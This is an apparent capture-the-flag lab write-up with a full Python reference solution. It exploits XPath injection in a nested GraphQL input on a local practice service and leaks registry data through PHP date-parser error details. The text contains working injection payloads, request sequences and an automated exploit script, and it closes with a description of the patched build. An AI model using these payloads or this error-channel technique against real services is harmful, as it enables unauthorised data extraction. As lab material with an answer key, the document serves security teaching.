# GQL-VH-02 · Retention rule validator: errors only from a nested input

**Goal:** read the code of the disposal authority approved for the accounts payable boxes BOX-4412 and BOX-4415. It
changes at every reset.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0, no variable binding. **API:** Workplace GraphQL, `http://127.0.0.1:8780/graphql` (introspection on). **Account:** jordan.reyes.

## 1. A token and the schema

```http
POST /api/auth/token HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/xml

<tokenRequest><username>jordan.reyes</username><password>LAB_ACCOUNT_PASSWORD</password></tokenRequest>
```

```bash
TOKEN=$(curl -s -H 'Content-Type: application/xml' --data "<tokenRequest><username>jordan.reyes</username><password>$LAB_ACCOUNT_PASSWORD</password></tokenRequest>" http://127.0.0.1:8780/api/auth/token | sed -nE 's/.*token="([^"]+)".*/\1/p')
```

The reply is `<tokenResponse token="nxc_…" expires="…"/>`; every GraphQL call below sends `Authorization: Bearer
$TOKEN` (a signed-in browser session with the `X-CSRF-Token` header works as well).

Introspection lists `validateRetentionRule(rule: RetentionRuleInput!): RetentionRuleCheck!`, "Check a retention rule
before it is sent to the Records Centre: the retention schedule it falls under, the registry documents of the series
it would reach and the date of its next review. Nothing is saved." Follow its argument down, one input type at a time:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($name: String!) { __type(name: $name) { name inputFields { name description type { kind name ofType { kind name } } } } }",
  "variables": {
    "name": "RetentionRuleInput"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($name: String!) { __type(name: $name) { name inputFields { name description type { kind name ofType { kind name } } } } }",
  "variables": {
    "name": "RetentionRuleInput"
  }
}
JSON
```

- `RetentionRuleInput`: `series` (`RetentionSeries`, an enum of department codes), `action` (`RetentionAction`, an
  enum) and `schedule` (`RetentionScheduleInput`).
- `RetentionScheduleInput`: `years` (`Int`, "1 to 100"), `from` (`RetentionTrigger`, an enum) and `review`
  (`RetentionReviewInput`).
- `RetentionReviewInput`: `after` (`String`): "A date (2027-03-31) or an event of the retention calendar, such as
  end-of-financial-year, tax-year-end or policy-review. At most 40 characters."

GraphQL itself refuses anything but enum values and integers in the other fields. The only free text in the whole
rule is `rule.schedule.review.after`, three levels down.

## 2. A normal check

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($rule: RetentionRuleInput!) { validateRetentionRule(rule: $rule) { valid schedule recordsAffected nextReview warnings } }",
  "variables": {
    "rule": {
      "series": "FIN",
      "action": "DESTROY",
      "schedule": {
        "years": 7,
        "from": "CLOSED",
        "review": {
          "after": "end-of-financial-year"
        }
      }
    }
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($rule: RetentionRuleInput!) { validateRetentionRule(rule: $rule) { valid schedule recordsAffected nextReview warnings } }",
  "variables": {
    "rule": {
      "series": "FIN",
      "action": "DESTROY",
      "schedule": {
        "years": 7,
        "from": "CLOSED",
        "review": {
          "after": "end-of-financial-year"
        }
      }
    }
  }
}
JSON
```

```json
{
  "data": {
    "validateRetentionRule": {
      "valid": true,
      "schedule": "FIN-07",
      "recordsAffected": 7,
      "nextReview": "2027-03-31",
      "warnings": []
    }
  }
}
```

A date works as well (`2027-01-31` gives `"nextReview": "2027-01-31"`), and an unknown event is named in the
error: `year-end` gets "rule.schedule.review.after: there is no retention calendar event year-end."
(`VALIDATION`). Everything else is generic: `"years": 0` gets "The rule is not valid."

## 3. Fingerprint: which errors say anything

Send these as `after`, one at a time (only the variable changes). First a trailing quote,
`end-of-financial-year'`:

```json
{
  "data": null,
  "errors": [
    {
      "message": "The rule could not be checked.",
      "locations": [
        {
          "line": 1,
          "column": 38
        }
      ],
      "path": [
        "validateRetentionRule"
      ],
      "extensions": {
        "code": "INTERNAL"
      }
    }
  ]
}
```

The value reaches an expression and breaks it, but the expression's own errors carry nothing to read. Then:

- `end of year`: "rule.schedule.review.after: a date or an event name, without spaces." (`VALIDATION`). Any
  whitespace is refused, and 41 characters get "rule.schedule.review.after: at most 40 characters."
- `x'or'1'='1`: `"nextReview": "2027-03-31"`, the first event's date. XPath needs no spaces around `or` when
  quotes separate the tokens, so the value is pasted into a quoted literal of the calendar lookup, something like
  `string(/registry/retention-calendar/event[@name='…']/@date)`, and the lookup returns a date attribute's text.

Now make the lookup return text that is not a date. `x'or'1'='1']/@name|/x[@y='` (26 characters) turns the path
into a union whose first node, in document order, is the first event's `name`:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($rule: RetentionRuleInput!) { validateRetentionRule(rule: $rule) { valid schedule recordsAffected nextReview warnings } }",
  "variables": {
    "rule": {
      "series": "FIN",
      "action": "DESTROY",
      "schedule": {
        "years": 7,
        "from": "CLOSED",
        "review": {
          "after": "x'or'1'='1']/@name|/x[@y='"
        }
      }
    }
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($rule: RetentionRuleInput!) { validateRetentionRule(rule: $rule) { valid schedule recordsAffected nextReview warnings } }",
  "variables": {
    "rule": {
      "series": "FIN",
      "action": "DESTROY",
      "schedule": {
        "years": 7,
        "from": "CLOSED",
        "review": {
          "after": "x'or'1'='1']/@name|/x[@y='"
        }
      }
    }
  }
}
JSON
```

```json
{
  "data": null,
  "errors": [
    {
      "message": "rule.schedule.review.after: the review date could not be read.",
      "locations": [
        {
          "line": 1,
          "column": 38
        }
      ],
      "path": [
        "validateRetentionRule"
      ],
      "extensions": {
        "code": "VALIDATION",
        "detail": "Failed to parse time string (end-of-financial-year) at position 0 (e): The timezone could not be found in the database"
      }
    }
  ]
}
```

`extensions.detail` is the message of PHP's date parser (`DateTimeImmutable`; "The timezone could not be found in
the database" is how it rejects a word it does not know). It quotes the **text the lookup returned**, not the text
you sent. That is the channel: whatever node the lookup selects comes back in the detail, as long as its text does
not read as a date. The engine is PHP's DOMXPath (libxml2, XPath 1.0); the service never shows its own XPath
errors.

## 4. The registry's last section in one error

There is no room for long paths in 40 characters, and the names of the registry's sections are unknown. But
`/*/*[last()]` is the last section of whatever document this is, and the string value of an element is all of the
text inside it:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <token>
Content-Type: application/json

{
  "query": "query ($rule: RetentionRuleInput!) { validateRetentionRule(rule: $rule) { valid schedule recordsAffected nextReview warnings } }",
  "variables": {
    "rule": {
      "series": "FIN",
      "action": "DESTROY",
      "schedule": {
        "years": 7,
        "from": "CLOSED",
        "review": {
          "after": "']|/*/*[last()]|/x[@y='"
        }
      }
    }
  }
}
```

```bash
curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/graphql <<'JSON'
{
  "query": "query ($rule: RetentionRuleInput!) { validateRetentionRule(rule: $rule) { valid schedule recordsAffected nextReview warnings } }",
  "variables": {
    "rule": {
      "series": "FIN",
      "action": "DESTROY",
      "schedule": {
        "years": 7,
        "from": "CLOSED",
        "review": {
          "after": "']|/*/*[last()]|/x[@y='"
        }
      }
    }
  }
}
JSON
```

The expression is `string(/registry/retention-calendar/event[@name='']|/*/*[last()]|/x[@y='']/@date)`: no event
has an empty name and `/x` does not exist, so the first node of the union is the last section. The reply (blank lines
shortened):

```json
{
  "data": null,
  "errors": [
    {
      "message": "rule.schedule.review.after: the review date could not be read.",
      "locations": [
        {
          "line": 1,
          "column": 38
        }
      ],
      "path": [
        "validateRetentionRule"
      ],
      "extensions": {
        "code": "VALIDATION",
        "detail": "Failed to parse time string (\n      Leavers' personnel files closed before April 2020\n      DSP-27YCFL7HP2\n    \n      Accounts payable 2019 to 2020: boxes BOX-4412 and BOX-4415\n      DSP-…\n  ) at position 0 (L): The timezone could not be found in the database"
      }
    }
  ]
}
```

The section is the retention calendar itself: its events and schedules are attributes only, so its text is the two
disposal authorities, each with its scope and its code. The code under "Accounts payable 2019 to 2020: boxes BOX-4412
and BOX-4415" is the per-reset disposal code (`DSP-` and ten characters). The lab is solved.

`']|/*/*[last()]/*[last()]|/x[@y='` (33 characters) narrows the answer to the last authority alone.

## 5. The patched build

The value must be a date or an event name (`^[a-z][a-z0-9-]{1,39}$`). The calendar is read with a constant
expression and the name compared in PHP, calendar dates are parsed strictly, and no parser message is ever returned:
`x'or'1'='1` and both payloads above get "a date or an event name, without spaces."

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""GQL-VH-02 reference solution: the retention rule validator, read through the errors of a nested input.

1. Introspection: Query.validateRetentionRule(rule: RetentionRuleInput!). Every top-level field of the rule is an
   enum or a number; the only free text is three levels down, rule.schedule.review.after (a date or the name of
   an event in the retention calendar).
2. Fingerprint: errors are generic, except one: when the looked-up review date is not a date, extensions.detail
   carries PHP's date parser message, which quotes the text the lookup returned (not the text sent).
3. The event name is pasted into the calendar lookup. With at most 40 characters and no spaces, a union returns
   the last section of the registry instead of a date, and the parser's message quotes all of its text.
4. The disposal authority for the accounts payable boxes is in that text, with its code.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import json
import os
import re
import sys
import urllib.error
import urllib.request

LAB = "GQL-VH-02"
USERNAME = "jordan.reyes"
MAX_AFTER = 40
CHECK = ("query ($rule: RetentionRuleInput!) { validateRetentionRule(rule: $rule) "
         "{ valid schedule recordsAffected nextReview warnings } }")
TYPE = ("query ($name: String!) { __type(name: $name) { name inputFields { name "
        "type { kind name ofType { kind name ofType { kind name } } } } } }")
PARSER = re.compile(r"^Failed to parse time string \((.*)\) at position \d+", re.S)


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.calls = 0

    def http(self, method, path, body=None, headers=None):
        req = urllib.request.Request(self.base + path, data=body.encode("utf-8") if body is not None else None,
                                     method=method, headers=headers or {})
        self.calls += 1
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")

    def graphql(self, query, variables=None):
        status, text = self.http("POST", "/graphql", json.dumps({"query": query, "variables": variables or {}}),
                                 {"Content-Type": "application/json", "Authorization": f"Bearer {self.token}"})
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def unwrap(kind):
    """The named type inside NON_NULL and LIST wrappers."""
    while kind and not kind.get("name"):
        kind = kind.get("ofType")
    return (kind or {}).get("name")


def rule(after):
    return {"rule": {"series": "FIN", "action": "DESTROY",
                     "schedule": {"years": 7, "from": "CLOSED", "review": {"after": after}}}}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    c = Client(args.url)
    status, text = c.http("POST", "/api/auth/token",
                          f"<tokenRequest><username>{USERNAME}</username><password>{html.escape(args.password)}"
                          "</password></tokenRequest>", {"Content-Type": "application/xml"})
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    c.token = token.group(1)

    # Step 1: introspection, down to the only free-text field of the rule.
    path, type_name = [], "RetentionRuleInput"
    for wanted in ("schedule", "review", "after"):
        fields = ((c.graphql(TYPE, {"name": type_name}).get("data") or {}).get("__type") or {}).get("inputFields") or []
        field = next((f for f in fields if f["name"] == wanted), None)
        if field is None:
            finish(False, reason=f"{type_name} has no {wanted} field")
        path.append(wanted)
        type_name = unwrap(field["type"])
    log(f"free text at rule.{'.'.join(path)} ({type_name})")
    normal = c.graphql(CHECK, rule("end-of-financial-year"))
    log(f"end-of-financial-year: {json.dumps(normal.get('data'))}")

    def detail(after):
        if len(after) > MAX_AFTER or " " in after:
            finish(False, reason=f"value over {MAX_AFTER} characters or with a space: {after}")
        errors = c.graphql(CHECK, rule(after)).get("errors") or [{}]
        text = (errors[0].get("extensions") or {}).get("detail") or ""
        quoted = PARSER.match(text)
        return quoted.group(1) if quoted else None, errors[0].get("message")

    # Step 2: the lookup can be made to return something that is not a date (an event's name).
    name, message = detail("x'or'1'='1']/@name|/x[@y='")
    if name is None:
        finish(False, reason=f"no parser detail for an injected event name ({message})")
    log(f"the date parser quotes the looked-up text: {name!r}")

    # Step 3: the registry's last section, all of its text, in one error.
    section, message = detail("']|/*/*[last()]|/x[@y='")
    if not section:
        finish(False, reason=f"the last section could not be read ({message})")
    lines = [line.strip() for line in section.splitlines() if line.strip()]
    log(f"last section: {lines}")

    # Step 4: the authority whose scope names the accounts payable boxes, then its code.
    for i, line in enumerate(lines):
        if "Accounts payable" in line and i + 1 < len(lines) and re.fullmatch(r"DSP-[A-Z0-9]{10}", lines[i + 1]):
            log(f"{c.calls} requests")
            finish(True, scope=line, disposal_code=lines[i + 1])
    finish(False, reason="no disposal authority for the accounts payable boxes in the last section")


if __name__ == "__main__":
    main()
```
